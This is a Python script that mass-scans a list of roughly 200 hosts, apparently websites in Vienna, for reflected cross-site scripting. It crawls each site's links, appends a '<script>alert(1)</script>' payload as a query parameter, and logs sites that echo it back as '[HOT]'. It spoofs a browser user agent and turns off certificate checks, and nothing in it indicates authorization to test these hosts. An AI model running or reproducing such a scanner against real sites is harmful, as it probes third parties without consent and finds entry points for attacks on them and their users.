import json, requests, urllib3, re, time
from urllib.parse import urljoin

urllib3.disable_warnings()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
hosts = json.load(open('/tmp/wien_200_hosts.json'))
print(f"Quick scan {len(hosts)} hosts...")

payload = "<script>alert(1)</script>"
found = []
for host in hosts:
    base = f"https://{host}/"
    try:
        r = requests.get(base, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
        if r.status_code != 200:
            continue
        body = r.text
        links = re.findall(r'href=["\']([^"\']*)["\']', body)
        urls = set()
        for link in links:
            full = urljoin(base, link)
            if host in full:
                urls.add(full)
        urls.add(base)
        for url in list(urls)[:10]:
            test_url = url + ("&" if "?" in url else "?") + "q=" + requests.utils.quote(payload)
            try:
                r2 = requests.get(test_url, headers={"User-Agent": UA}, verify=False, timeout=8, allow_redirects=True)
                if payload in r2.text:
                    found.append({"host": host, "url": test_url})
                    print(f"  [HOT] {host}")
            except:
                pass
    except:
        pass
    time.sleep(0.1)

print(f"\nTotal found: {len(found)}")
json.dump(found, open('/tmp/wien_quick_results.json','w'), indent=2)
